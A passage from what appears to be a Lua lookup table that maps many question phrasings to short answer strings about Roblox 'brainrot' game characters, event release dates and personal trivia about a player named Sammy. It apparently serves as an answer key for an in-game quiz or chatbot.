    ["three reworked brainrots"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["tie"] = "tie",
    ["tipi tacos"] = "lostipitacos",
    ["tipi topi"] = "tipitopitaco",
    ["tipi topi taco"] = "tipitopitaco",
    ["tipitopitaco"] = "tipitopitaco",
    ["today admin abuse"] = "hydraserpent",
    ["today admin abuse brainrot"] = "hydraserpent",
    ["today brainrot"] = "hydraserpent",
    ["today ritual"] = "money",
    ["today update"] = "hydraserpent",
    ["today update brainrot"] = "hydraserpent",
    ["todays admin abuse"] = "hydraserpent",
    ["todays admin abuse brainrot"] = "lupaandlipa",
    ["todays brainrot"] = "hydraserpent",
    ["todays ritual"] = "money",
    ["todays update"] = "hydraserpent",
    ["todays update brainrot"] = "hydraserpent",
    ["toilet"] = "skibiditoilet",
    ["toilet color"] = "white",
    ["tombstone trait"] = "riptombstone",
    ["tombstone trait date"] = "october2025",
    ["tombstone trait month"] = "october",
    ["tombstone trait release"] = "october2025",
    ["tombstone trait release date"] = "october2025",
    ["tombstone trait release month"] = "october",
    ["tombstone trait release year"] = "2025",
    ["tombstone trait year"] = "2025",
    ["top brainrot in game"] = "spyderelephant",
    ["top brainrot in the game"] = "spyderelephant",
    ["top mutation"] = "crystal",
    ["top taco merchant"] = "sammynitruckini",
    ["torrtuginni"] = "torrtuginnidragonfrutini",
    ["torrtuginni dragonfrutini"] = "torrtuginnidragonfrutini",
    ["torrtuginnidragonfrutini"] = "torrtuginnidragonfrutini",
    ["tortinii"] = "bombardinitortinii",
    ["total 1 of 1 brainrots"] = "155",
    ["total 1 of 1 brainrots exist"] = "155",
    ["total 1 of 1s"] = "155",
    ["total 1 of 1s exist"] = "155",
    ["total exist count of strawberry elephant"] = "2348",
    ["total exist count of strawberry elephants"] = "2348",
    ["trade machine"] = "february2026",
    ["trade machine date"] = "february2026",
    ["trade machine day"] = "21",
    ["trade machine month"] = "february",
    ["trade machine release"] = "february2026",
    ["trade machine release date"] = "february2026",
    ["trade machine release day"] = "21",
    ["trade machine release month"] = "february",
    ["trade machine release year"] = "2026",
    ["trade machine year"] = "2026",
    ["trade plaza"] = "june2026",
    ["trade plaza date"] = "june2026",
    ["trade plaza day"] = "13",
    ["trade plaza month"] = "june",
    ["trade plaza release"] = "june2026",
    ["trade plaza release date"] = "june2026",
    ["trade plaza release day"] = "13",
    ["trade plaza release month"] = "june",
    ["trade plaza release year"] = "2026",
    ["trade plaza year"] = "2026",
    ["trading machine"] = "june2026",
    ["trading machine date"] = "june2026",
    ["trading machine day"] = "11",
    ["trading machine month"] = "june",
    ["trading machine release"] = "june2026",
    ["trading machine release date"] = "june2026",
    ["trading machine release day"] = "11",
    ["trading machine release month"] = "june",
    ["trading machine release year"] = "2026",
    ["trading machine year"] = "2026",
    ["trait admin abuse"] = "sleepy",
    ["trait from admin abuse war"] = "sleepy",
    ["trait from money ritual"] = "rainingmoney",
    ["trait from new ritual"] = "rainingmoney",
    ["trait from the admin abuse war"] = "sleepy",
    ["trait from the money ritual"] = "rainingmoney",
    ["trait in admin abuse war"] = "sleepy",
    ["trait in money ritual"] = "rainingmoney",
    ["trait in the admin abuse war"] = "sleepy",
    ["trait incubator"] = "april2026",
    ["trait incubator date"] = "april2026",
    ["trait incubator day"] = "4",
    ["trait incubator month"] = "april",
    ["trait incubator release"] = "april2026",
    ["trait incubator release date"] = "april2026",
    ["trait incubator release day"] = "4",
    ["trait incubator release month"] = "april",
    ["trait incubator release year"] = "2026",
    ["trait incubator year"] = "2026",
    ["trait money"] = "rainingmoney",
    ["trait obtainable in admin abuse"] = "sleepy",
    ["trait obtainable in admin abuse war"] = "sleepy",
    ["trait obtainable in the admin abuse war"] = "sleepy",
    ["trait puggy"] = "rainingmoney",
    ["tralalero"] = "tralalero",
    ["tralalerotralala"] = "tralalerotralala",
    ["tung sahur"] = "tungtungtungsahur",
    ["tung sahur crocidilo penisini"] = "tungtungtungsahurcrocidilopenisini",
    ["tung sahur crocodilo penisini"] = "tungtungtungsahurcrocidilopenisini",
    ["tung tung"] = "tungtung",
    ["tung tung attack"] = "tungtung",
    ["tung tung attack date"] = "june2025",
    ["tung tung attack month"] = "june",
    ["tung tung attack release"] = "june2025",
    ["tung tung attack release date"] = "june2025",
    ["tung tung attack release month"] = "june",
    ["tung tung attack release year"] = "2025",
    ["tung tung attack year"] = "2025",
    ["tung tung date"] = "june2025",
    ["tung tung month"] = "june",
    ["tung tung release"] = "june2025",
    ["tung tung release date"] = "june2025",
    ["tung tung release month"] = "june",
    ["tung tung release year"] = "2025",
    ["tung tung sahur"] = "tungtungtungsahur",
    ["tung tung sahur crocidilo penisini"] = "tungtungtungsahurcrocidilopenisini",
    ["tung tung sahur crocodilo penisini"] = "tungtungtungsahurcrocidilopenisini",
    ["tung tung trait"] = "tungtung",
    ["tung tung trait date"] = "june2025",
    ["tung tung trait month"] = "june",
    ["tung tung trait release"] = "june2025",
    ["tung tung trait release date"] = "june2025",
    ["tung tung trait release month"] = "june",
    ["tung tung trait release year"] = "2025",
    ["tung tung trait year"] = "2025",
    ["tung tung tung sahur"] = "tungtungtungsahur",
    ["tung tung tung sahur and crocidilo penisini"] = "tungtungtungsahurcrocidilopenisini",
    ["tung tung tung sahur crocidilo penisini"] = "tungtungtungsahurcrocidilopenisini",
    ["tung tung tung sahur crocodilo penisini"] = "tungtungtungsahurcrocidilopenisini",
    ["tung tung year"] = "2025",
    ["tung tung zombie"] = "tungtung",
    ["tung tung zombie date"] = "june2025",
    ["tung tung zombie month"] = "june",
    ["tung tung zombie release"] = "june2025",
    ["tung tung zombie release date"] = "june2025",
    ["tung tung zombie release month"] = "june",
    ["tung tung zombie release year"] = "2025",
    ["tung tung zombie year"] = "2025",
    ["tungtung"] = "tungtung",
    ["tungtungattack"] = "tungtungattack",
    ["tungtungtungsahur"] = "tungtungtungsahur",
    ["tungtungtungsahurcrocidilopenisini"] = "tungtungtungsahurcrocidilopenisini",
    ["two brainrots deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["two brainrots remove"] = "tungtungtungsahurcrocidilopenisini",
    ["two brainrots removed"] = "tungtungtungsahurcrocidilopenisini",
    ["two brainrots that got remove"] = "tungtungtungsahurcrocidilopenisini",
    ["two brainrots that got removed"] = "tungtungtungsahurcrocidilopenisini",
    ["two brainrots that were deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["two brainrots that were removed"] = "tungtungtungsahurcrocidilopenisini",
    ["two deleted brainrots"] = "tungtungtungsahurcrocidilopenisini",
    ["two removed brainrots"] = "tungtungtungsahurcrocidilopenisini",
    ["ufo"] = "ufo",
    ["unclito samito"] = "unclitosamito",
    ["unclitosamito"] = "unclitosamito",
    ["united states"] = "usa",
    ["upcoming fuse machine"] = "hauntedfuse",
    ["upcoming halloween fuse"] = "hauntedfuse",
    ["usa"] = "usa",
    ["valentine fuse"] = "february2026",
    ["valentine fuse date"] = "february2026",
    ["valentine fuse day"] = "14",
    ["valentine fuse month"] = "february",
    ["valentine fuse release"] = "february2026",
    ["valentine fuse release date"] = "february2026",
    ["valentine fuse release day"] = "14",
    ["valentine fuse release month"] = "february",
    ["valentine fuse release year"] = "2026",
    ["valentine fuse year"] = "2026",
    ["valentine machine"] = "february2026",
    ["valentine machine date"] = "february2026",
    ["valentine machine day"] = "14",
    ["valentine machine month"] = "february",
    ["valentine machine release"] = "february2026",
    ["valentine machine release date"] = "february2026",
    ["valentine machine release day"] = "14",
    ["valentine machine release month"] = "february",
    ["valentine machine release year"] = "2026",
    ["valentine machine year"] = "2026",
    ["valentine trait"] = "chocolate",
    ["valentine trait date"] = "february2026",
    ["valentine trait month"] = "february",
    ["valentine trait release"] = "february2026",
    ["valentine trait release date"] = "february2026",
    ["valentine trait release month"] = "february",
    ["valentine trait release year"] = "2026",
    ["valentine trait year"] = "2026",
    ["valentines machine"] = "february2026",
    ["valentines machine date"] = "february2026",
    ["valentines machine day"] = "14",
    ["valentines machine month"] = "february",
    ["valentines machine release"] = "february2026",
    ["valentines machine release date"] = "february2026",
    ["valentines machine release day"] = "14",
    ["valentines machine release month"] = "february",
    ["valentines machine release year"] = "2026",
    ["valentines machine year"] = "2026",
    ["valorant"] = "valorant",
    ["valorant player"] = "valorant",
    ["visits"] = "72billion",
    ["visual meowl"] = "cyber",
    ["visual mutation"] = "cyber",
    ["visually best mutation for meowl"] = "cyber",
    ["visually best mutation for meowl date"] = "april2026",
    ["visually best mutation for meowl day"] = "18",
    ["visually best mutation for meowl month"] = "april",
    ["visually best mutation for meowl release"] = "april2026",
    ["visually best mutation for meowl release date"] = "april2026",
    ["visually best mutation for meowl release day"] = "18",
    ["visually best mutation for meowl release month"] = "april",
    ["visually best mutation for meowl release year"] = "2026",
    ["visually best mutation for meowl year"] = "2026",
    ["visually best mutation on meowl"] = "cyber",
    ["visually best mutation on meowl date"] = "april2026",
    ["visually best mutation on meowl day"] = "18",
    ["visually best mutation on meowl month"] = "april",
    ["visually best mutation on meowl release"] = "april2026",
    ["visually best mutation on meowl release date"] = "april2026",
    ["visually best mutation on meowl release day"] = "18",
    ["visually best mutation on meowl release month"] = "april",
    ["visually best mutation on meowl release year"] = "2026",
    ["visually best mutation on meowl year"] = "2026",
    ["visually meowl"] = "cyber",
    ["weigh"] = "250",
    ["weight"] = "250",
    ["what 2 brainrots got remove"] = "tungtungtungsahurcrocidilopenisini",
    ["what 2 brainrots got removed"] = "tungtungtungsahurcrocidilopenisini",
    ["what 2 brainrots were removed"] = "tungtungtungsahurcrocidilopenisini",
    ["what 3 brainrots got reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["what 3 brainrots were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["what are 2 brainrots that got removed"] = "tungtungtungsahurcrocidilopenisini",
    ["what are 2 brainrots that were removed"] = "tungtungtungsahurcrocidilopenisini",
    ["what are 3 brainrots that got reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["what are 3 brainrots that were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["what are the 2 brainrots that got removed"] = "tungtungtungsahurcrocidilopenisini",
    ["what are the 2 brainrots that were removed"] = "tungtungtungsahurcrocidilopenisini",
    ["what are the 3 brainrots that got reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["what are the 3 brainrots that were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["what are the three brainrots that were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["what are three brainrots that were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["what brainrot can you get from cave island"] = "draculino",
    ["what brainrot can you get from the cave island"] = "draculino",
    ["what brainrot can you obtain from cave island"] = "draculino",
    ["what brainrot can you obtain from the cave island"] = "draculino",
    ["what brainrot do you get from money ritual"] = "lospuggies",
    ["what brainrot do you get from new ritual"] = "lospuggies",
    ["what brainrot do you get from the money ritual"] = "lospuggies",
    ["what brainrot do you get from the new ritual"] = "lospuggies",
    ["what brainrot do you need for money ritual"] = "moneymoneypuggy",
    ["what brainrot do you need for new ritual"] = "moneymoneypuggy",
    ["what brainrot do you need for the new ritual"] = "moneymoneypuggy",
    ["what brainrot do you need to use for money ritual"] = "moneymoneypuggy",
    ["what brainrot do you need to use for new ritual"] = "moneymoneypuggy",
    ["what brainrot do you need to use for new ritual in today admin abuse"] = "moneymoneypuggy",
    ["what brainrot do you need to use for new ritual in today update"] = "moneymoneypuggy",
    ["what brainrot do you need to use for new ritual in todays admin abuse"] = "moneymoneypuggy",
    ["what brainrot do you need to use for new ritual in todays update"] = "moneymoneypuggy",
    ["what brainrot do you need to use for new ritual that was added today"] = "moneymoneypuggy",
    ["what brainrot do you need to use for the new ritual"] = "moneymoneypuggy",
    ["what brainrot does money ritual give"] = "lospuggies",
    ["what brainrot does new ritual give"] = "lospuggies",
    ["what brainrot does the money ritual give"] = "lospuggies",
    ["what brainrot does the new ritual give"] = "lospuggies",
    ["what brainrot got added last saturday"] = "orchidox",
    ["what brainrot got added last week"] = "orchidox",
    ["what brainrot got added today"] = "hydraserpent",
    ["what brainrot got deleted"] = "tungtungtungsahur",
    ["what brainrot got released last saturday"] = "orchidox",
    ["what brainrot got released last week"] = "orchidox",
    ["what brainrot got remove"] = "tungtungtungsahur",
    ["what brainrot got removed"] = "tungtungtungsahur",
    ["what brainrot got reworked"] = "sammynispyderini",
    ["what brainrot makes money ritual"] = "moneymoneypuggy",
    ["what brainrot makes new ritual"] = "moneymoneypuggy",
    ["what brainrot makes the money ritual"] = "moneymoneypuggy",
    ["what brainrot to use for money ritual"] = "moneymoneypuggy",
    ["what brainrot to use for new ritual"] = "moneymoneypuggy",
    ["what brainrot to use for the new ritual"] = "moneymoneypuggy",
    ["what brainrot was added in todays admin abuse"] = "lupaandlipa",
    ["what brainrot was added in todays update"] = "hydraserpent",
    ["what brainrot was added last saturday"] = "orchidox",
    ["what brainrot was added last week"] = "orchidox",
    ["what brainrot was added today"] = "hydraserpent",
    ["what brainrot was deleted"] = "tungtungtungsahur",
    ["what brainrot was released last saturday"] = "orchidox",
    ["what brainrot was released last week"] = "orchidox",
    ["what brainrot was removed"] = "tungtungtungsahur",
    ["what brainrot was reworked"] = "sammynispyderini",
    ["what brainrot you get from money ritual"] = "lospuggies",
    ["what brainrot you get from new ritual"] = "lospuggies",
    ["what brainrot you need for new ritual"] = "moneymoneypuggy",
    ["what brainrot you need to use for money ritual"] = "moneymoneypuggy",
    ["what brainrot you need to use for new ritual"] = "moneymoneypuggy",
    ["what brainrot you need to use for new ritual in today admin abuse"] = "moneymoneypuggy",
    ["what brainrot you need to use for new ritual in today update"] = "moneymoneypuggy",
    ["what brainrot you need to use for new ritual in todays admin abuse"] = "moneymoneypuggy",
    ["what brainrot you need to use for new ritual in todays update"] = "moneymoneypuggy",
    ["what brainrot you need to use for new ritual that was added in today update"] = "moneymoneypuggy",
    ["what brainrot you need to use for new ritual that was added in todays update"] = "moneymoneypuggy",
    ["what brainrot you need to use for new ritual that was added today"] = "moneymoneypuggy",
    ["what brainrots got deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["what brainrots got remove"] = "tungtungtungsahurcrocidilopenisini",
    ["what brainrots got removed"] = "tungtungtungsahurcrocidilopenisini",
    ["what brainrots got reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["what brainrots were deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["what brainrots were removed"] = "tungtungtungsahurcrocidilopenisini",
    ["what brainrots were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["what color are my pants"] = "red",
    ["what color are my shirt"] = "red",
    ["what color is draculino"] = "black",
    ["what color is his roblox avatar"] = "red",
    ["what color is his roblox skin"] = "yellow",
    ["what color is my avatar"] = "red",
    ["what color is my body skin"] = "yellow",
    ["what color is my car"] = "red",
    ["what color is my hair"] = "black",
    ["what color is my roblox avatar"] = "red",
    ["what color is my roblox skin"] = "yellow",
    ["what color is my shirt"] = "red",
    ["what color is new best brainrot in ltm"] = "black",
    ["what color is new brainrot"] = "black",
    ["what color is sammy avatar"] = "red",
    ["what color is sammy roblox avatar"] = "red",
    ["what color is sammy roblox skin"] = "yellow",
    ["what color is the new best brainrot in ltm"] = "black",
    ["what color is the new brainrot"] = "black",
    ["what colour is my hair"] = "black",
    ["what day was bee lucky block released"] = "22",
    ["what day was headless horseman released"] = "1",
    ["what day was john pork released"] = "1",
    ["what day was meowl released"] = "1",
    ["what day was orchidox released"] = "22",
    ["what day was skibidi toilet released"] = "1",
    ["what day was spyder elephant released"] = "1",
    ["what day was strawberry elephant released"] = "1",
    ["what egg can you get dragon cannelloni from"] = "dragonegg",
    ["what egg can you obtain dragon cannelloni from"] = "dragonegg",
    ["what egg contains dragon cannelloni"] = "dragonegg",
    ["what egg do you get dragon cannelloni from"] = "dragonegg",
    ["what egg does dragon cannelloni come from"] = "dragonegg",
    ["what egg does dragon cannelloni hatch from"] = "dragonegg",
    ["what egg is dragon cannelloni from"] = "dragonegg",
    ["what egg you can obtain dragon cannelloni from"] = "dragonegg",
    ["what event does money ritual give"] = "moneymoneypuggy",
    ["what event does new ritual give"] = "moneymoneypuggy",
    ["what event does the money ritual give"] = "moneymoneypuggy",
    ["what event does the new ritual give"] = "moneymoneypuggy",
    ["what fuse machine is coming next"] = "hauntedfuse",
    ["what game am i a competitive player at"] = "valorant",
    ["what game am i competitive at"] = "valorant",
    ["what game am i competitive in"] = "valorant",
    ["what game am i competitive player at"] = "valorant",
    ["what game do i enjoy playing"] = "fortnite",
    ["what game do i hate"] = "growagarden",
    ["what game do i hate most"] = "growagarden",
    ["what game do i hate the most"] = "growagarden",
    ["what game do i like to play"] = "fortnite",
    ["what game do i love"] = "fortnite",
    ["what game do i love to play"] = "fortnite",
    ["what game do i play competitive"] = "valorant",
    ["what game do i play competitively"] = "valorant",
    ["what game does sammy enjoy playing"] = "fortnite",
    ["what game does sammy hate"] = "growagarden",
    ["what game does sammy hate most"] = "growagarden",
    ["what game does sammy hate the most"] = "growagarden",
    ["what game does sammy like to play"] = "fortnite",
    ["what game does sammy love"] = "fortnite",
    ["what game does sammy love to play"] = "fortnite",
    ["what game does sammy play competitive"] = "valorant",
    ["what game does sammy play competitively"] = "valorant",
    ["what game i am competitive at"] = "valorant",
    ["what game i am competitive player at"] = "valorant",
    ["what game i enjoy playing"] = "fortnite",
    ["what game i hate"] = "growagarden",
    ["what game i hate most"] = "growagarden",
    ["what game i hate the most"] = "growagarden",
    ["what game i like to play"] = "fortnite",
    ["what game i love"] = "fortnite",
    ["what game i love to play"] = "fortnite",
    ["what game i play competitive"] = "valorant",
    ["what game i play competitively"] = "valorant",
    ["what game is better than 1 speed keyboard escape"] = "growagarden",
    ["what game is better than 1speedkeyboardescape"] = "growagarden",
    ["what game is sammy a competitive player at"] = "valorant",
    ["what game is sammy competitive at"] = "valorant",
    ["what game is sammy competitive player at"] = "valorant",
    ["what game is worse than grow a garden"] = "1speedkeyboardescape",
    ["what game is worse than growagarden"] = "1speedkeyboardescape",
    ["what game is worser than grow a garden"] = "1speedkeyboardescape",
    ["what game is worser than growagarden"] = "1speedkeyboardescape",
    ["what game sammy hates"] = "growagarden",
    ["what game sammy hates most"] = "growagarden",
    ["what game sammy hates the most"] = "growagarden",
    ["what game sammy likes to play"] = "fortnite",
    ["what game sammy loves"] = "fortnite",
    ["what game sammy loves to play"] = "fortnite",
    ["what group do i hate"] = "secretverse",
    ["what group do i hate most"] = "secretverse",
    ["what group do i hate the most"] = "secretverse",
    ["what group does sammy hate"] = "secretverse",
    ["what group does sammy hate most"] = "secretverse",
    ["what group does sammy hate the most"] = "secretverse",
    ["what is 2nd name of sammy"] = "brakta",
    ["what is coming for halloween"] = "hauntedfuse",
    ["what is coming in halloween"] = "hauntedfuse",
    ["what is his roblox avatar color"] = "red",
    ["what is his roblox skin color"] = "yellow",
    ["what is my 2nd name"] = "brakta",
    ["what is my body skin color"] = "yellow",
    ["what is my cat called"] = "nova",
    ["what is my cat name"] = "nova",
    ["what is my cats name"] = "nova",
    ["what is my dog called"] = "rocky",
    ["what is my dog name"] = "rocky",
    ["what is my dogs name"] = "rocky",
    ["what is my favorite game"] = "fortnite",
    ["what is my favorite mutation"] = "galaxy",
    ["what is my favorite number"] = "67",
    ["what is my favorite visual mutation for meowl"] = "cyber",
    ["what is my favourite game"] = "fortnite",
    ["what is my favourite mutation"] = "galaxy",
    ["what is my favourite number"] = "67",
    ["what is my favourite visual mutation for meowl"] = "cyber",
    ["what is my hair color"] = "black",
    ["what is my hair colour"] = "black",
    ["what is my last name"] = "brakta",
    ["what is my least favorite game"] = "growagarden",
    ["what is my least favorite group"] = "secretverse",
    ["what is my least favorite studio"] = "secretverse",
    ["what is my least favourite game"] = "growagarden",
    ["what is my least favourite group"] = "secretverse",
    ["what is my least favourite studio"] = "secretverse",
    ["what is my middle name"] = "brakta",
    ["what is my pet name"] = "rocky",
    ["what is my roblox avatar color"] = "red",
    ["what is my roblox skin color"] = "yellow",
    ["what is my second name"] = "brakta",
    ["what is my surname"] = "brakta",
    ["what is next fuse machine"] = "hauntedfuse",
    ["what is sammy 2nd name"] = "brakta",
    ["what is sammy cat name"] = "nova",
    ["what is sammy dog name"] = "rocky",
    ["what is sammy favorite game"] = "fortnite",
    ["what is sammy favorite mutation"] = "galaxy",
    ["what is sammy favorite number"] = "67",
    ["what is sammy favourite game"] = "fortnite",
    ["what is sammy favourite mutation"] = "galaxy",
    ["what is sammy favourite number"] = "67",
    ["what is sammy least favorite game"] = "growagarden",
    ["what is sammy least favorite group"] = "secretverse",
    ["what is sammy least favorite studio"] = "secretverse",
    ["what is sammy least favourite game"] = "growagarden",
    ["what is sammy least favourite group"] = "secretverse",
    ["what is sammy least favourite studio"] = "secretverse",
    ["what is sammy pet name"] = "rocky",
    ["what is sammy roblox avatar color"] = "red",
    ["what is sammy roblox skin color"] = "yellow",
    ["what is sammy second name"] = "brakta",
    ["what is sammys 2nd name"] = "brakta",
    ["what is sammys cat called"] = "nova",
    ["what is sammys cat name"] = "nova",
    ["what is sammys cats name"] = "nova",
    ["what is sammys dog called"] = "rocky",
    ["what is sammys dog name"] = "rocky",
    ["what is sammys dogs name"] = "rocky",
    ["what is sammys favorite game"] = "fortnite",
    ["what is sammys favorite mutation"] = "galaxy",
    ["what is sammys favorite number"] = "67",
    ["what is sammys favourite game"] = "fortnite",
    ["what is sammys favourite mutation"] = "galaxy",
    ["what is sammys favourite number"] = "67",
    ["what is sammys least favorite game"] = "growagarden",
    ["what is sammys least favorite group"] = "secretverse",
    ["what is sammys least favorite studio"] = "secretverse",
    ["what is sammys least favourite game"] = "growagarden",
    ["what is sammys least favourite group"] = "secretverse",
    ["what is sammys least favourite studio"] = "secretverse",
    ["what is sammys pet name"] = "rocky",
    ["what is sammys second name"] = "brakta",
    ["what is second name of sammy"] = "brakta",
    ["what is the 1st bee"] = "beeloco",
    ["what is the 1st bee brainrot"] = "beeloco",
    ["what is the 1st bee brainrot in game"] = "beeloco",
    ["what is the 1st bee brainrot in sab"] = "beeloco",
    ["what is the 1st bee brainrot in the game"] = "beeloco",
    ["what is the 1st bee in game"] = "beeloco",
    ["what is the 1st bee in sab"] = "beeloco",
    ["what is the 1st bee in the game"] = "beeloco",
    ["what is the 1st og"] = "strawberryelephant",
    ["what is the 1st og brainrot"] = "strawberryelephant",
    ["what is the 1st snake"] = "hydraserpent",
    ["what is the 1st snake brainrot"] = "hydraserpent",
    ["what is the 1st snake brainrot added"] = "hydraserpent",
    ["what is the 1st snake brainrot ever added"] = "hydraserpent",
    ["what is the 1st snake brainrot that was added"] = "hydraserpent",
    ["what is the 1st snake brainrot that was ever added"] = "hydraserpent",
    ["what is the 2nd best brainrot"] = "strawberryelephant",
    ["what is the 2nd best brainrot in game"] = "strawberryelephant",
    ["what is the 2nd best brainrot in the game"] = "strawberryelephant",
    ["what is the 2nd og brainrot"] = "meowl",
    ["what is the 3 headed brainrot"] = "hydraserpent",
    ["what is the 3rd og brainrot"] = "skibiditoilet",
    ["what is the 4th 3 headed"] = "hydraserpent",
    ["what is the 4th 3 headed brainrot"] = "hydraserpent",
    ["what is the 4th og brainrot"] = "headlesshorseman",
    ["what is the 4th three headed"] = "hydraserpent",
    ["what is the 4th three headed brainrot"] = "hydraserpent",
    ["what is the 5th og brainrot"] = "johnpork",
    ["what is the 6th brainrot based off a mythical creature"] = "hydraserpent",
    ["what is the 6th brainrot based on a mythical creature"] = "hydraserpent",
    ["what is the 6th brainrot to be based off a mythical creature"] = "hydraserpent",
    ["what is the 6th brainrot to be based on a mythical creature"] = "hydraserpent",
    ["what is the 6th mythical brainrot"] = "hydraserpent",
    ["what is the 6th mythical creature"] = "hydraserpent",
    ["what is the 6th mythical creature brainrot"] = "hydraserpent",
    ["what is the 6th og brainrot"] = "spyderelephant",
    ["what is the best brainrot added in todays admin abuse"] = "lupaandlipa",
    ["what is the best brainrot added in todays update"] = "lupaandlipa",
    ["what is the best brainrot added last saturday"] = "orchidox",
    ["what is the best brainrot added last week"] = "orchidox",
    ["what is the best brainrot added today"] = "lupaandlipa",
    ["what is the best brainrot except spyder elephant"] = "strawberryelephant",
    ["what is the best brainrot except spyderelephant"] = "strawberryelephant",
    ["what is the best brainrot from bee lucky block"] = "orchidox",
    ["what is the best brainrot from the bee lucky block"] = "orchidox",
    ["what is the best brainrot in bee lucky block"] = "orchidox",
    ["what is the best brainrot in the bee lucky block"] = "orchidox",
    ["what is the best brainrot released last saturday"] = "orchidox",
    ["what is the best brainrot released last week"] = "orchidox",
    ["what is the best brainrot that was added in todays admin abuse"] = "lupaandlipa",
    ["what is the best brainrot that was added in todays update"] = "lupaandlipa",
    ["what is the best brainrot that was added last saturday"] = "orchidox",
    ["what is the best brainrot that was added last week"] = "orchidox",
    ["what is the best brainrot that was added today"] = "lupaandlipa",
    ["what is the best brainrot that was released last week"] = "orchidox",
    ["what is the best brainrot without spyder elephant"] = "strawberryelephant",
    ["what is the best brainrot without spyderelephant"] = "strawberryelephant",
    ["what is the best mutation"] = "crystal",
    ["what is the best mutation currently"] = "crystal",
    ["what is the best mutation for meowl visually"] = "cyber",
    ["what is the best mutation for my favorite brainrot visually"] = "cyber",
    ["what is the best mutation right now"] = "crystal",
    ["what is the best mutation rn"] = "crystal",
    ["what is the best visual mutation for meowl"] = "cyber",
    ["what is the cat name"] = "nova",
    ["what is the color of my roblox avatar"] = "red",
    ["what is the color of new best brainrot in ltm"] = "black",
    ["what is the color of the new best brainrot in ltm"] = "black",
    ["what is the dog name"] = "rocky",
    ["what is the fifth og brainrot"] = "johnpork",
    ["what is the first bee"] = "beeloco",
    ["what is the first bee brainrot"] = "beeloco",
    ["what is the first bee brainrot in game"] = "beeloco",
    ["what is the first bee brainrot in sab"] = "beeloco",
    ["what is the first bee brainrot in the game"] = "beeloco",
    ["what is the first bee in game"] = "beeloco",
    ["what is the first bee in sab"] = "beeloco",
    ["what is the first bee in the game"] = "beeloco",
    ["what is the first og"] = "strawberryelephant",
    ["what is the first og brainrot"] = "strawberryelephant",
    ["what is the first snake"] = "hydraserpent",
    ["what is the first snake brainrot"] = "hydraserpent",
    ["what is the first snake brainrot added"] = "hydraserpent",
    ["what is the first snake brainrot ever added"] = "hydraserpent",
    ["what is the first snake brainrot that was added"] = "hydraserpent",
    ["what is the first snake brainrot that was ever added"] = "hydraserpent",
    ["what is the flying bee gear"] = "flyingbee",
    ["what is the fourth 3 headed"] = "hydraserpent",
    ["what is the fourth 3 headed brainrot"] = "hydraserpent",
    ["what is the fourth og brainrot"] = "headlesshorseman",
    ["what is the fourth three headed"] = "hydraserpent",
    ["what is the fourth three headed brainrot"] = "hydraserpent",
    ["what is the latest snake brainrot"] = "hydraserpent",
    ["what is the money ritual"] = "money",
    ["what is the most op brainrot"] = "orchidox",
    ["what is the most op brainrot added"] = "orchidox",
    ["what is the most op brainrot added recently"] = "orchidox",
    ["what is the most op brainrot added today"] = "lupaandlipa",
    ["what is the most op brainrot from bee lucky block"] = "orchidox",
    ["what is the most op brainrot from the bee lucky block"] = "orchidox",
    ["what is the most op brainrot in bee lucky block"] = "orchidox",
    ["what is the most op brainrot in the bee lucky block"] = "orchidox",
    ["what is the most op brainrot recently"] = "orchidox",
    ["what is the most op brainrot released"] = "orchidox",
    ["what is the most op brainrot released recently"] = "orchidox",
    ["what is the most op brainrot that was added"] = "orchidox",
    ["what is the most op brainrot that was added recently"] = "orchidox",
    ["what is the most op brainrot that was added today"] = "lupaandlipa",
    ["what is the most op brainrot that was released"] = "orchidox",
    ["what is the most op brainrot that was released recently"] = "orchidox",
    ["what is the mythical creature brainrot"] = "hydraserpent",
    ["what is the name of my dog"] = "rocky",
    ["what is the name of sammy dog"] = "rocky",
    ["what is the name of sammys dog"] = "rocky",
    ["what is the new bee gear"] = "flyingbee",
    ["what is the new flying bee gear"] = "flyingbee",
    ["what is the new ritual added today"] = "money",
    ["what is the new ritual in today admin abuse"] = "money",
    ["what is the new ritual in today update"] = "money",
    ["what is the new ritual in todays admin abuse"] = "money",
    ["what is the new ritual in todays update"] = "money",
    ["what is the new snake"] = "hydraserpent",
    ["what is the new snake brainrot"] = "hydraserpent",
    ["what is the new snake brainrot his name"] = "hydraserpent",
    ["what is the new snake brainrot name"] = "hydraserpent",
    ["what is the new snake brainrots name"] = "hydraserpent",
    ["what is the newest snake brainrot"] = "hydraserpent",
    ["what is the next fuse machine"] = "hauntedfuse",
    ["what is the op brainrot that was added recently"] = "lupaandlipa",
    ["what is the op brainrot that was recently added"] = "lupaandlipa",
    ["what is the op brainrot that was recently released"] = "lupaandlipa",
    ["what is the op brainrot that was released recently"] = "lupaandlipa",
    ["what is the second best brainrot"] = "strawberryelephant",
    ["what is the second best brainrot in game"] = "strawberryelephant",
    ["what is the second best brainrot in the game"] = "strawberryelephant",
    ["what is the second og brainrot"] = "meowl",
    ["what is the sixth brainrot based off a mythical creature"] = "hydraserpent",
    ["what is the sixth brainrot based on a mythical creature"] = "hydraserpent",
    ["what is the sixth brainrot to be based off a mythical creature"] = "hydraserpent",
    ["what is the sixth brainrot to be based on a mythical creature"] = "hydraserpent",
    ["what is the sixth mythical brainrot"] = "hydraserpent",
    ["what is the sixth mythical creature"] = "hydraserpent",
    ["what is the sixth mythical creature brainrot"] = "hydraserpent",
    ["what is the sixth og brainrot"] = "spyderelephant",
    ["what is the snake brainrot"] = "hydraserpent",
    ["what is the snake brainrot his name"] = "hydraserpent",
    ["what is the snake brainrot name"] = "hydraserpent",
    ["what is the snake brainrots name"] = "hydraserpent",
    ["what is the third og brainrot"] = "skibiditoilet",
    ["what is the three headed brainrot"] = "hydraserpent",
    ["what island is draculino from"] = "caveisland",
    ["what material is spyder elephant"] = "silver",
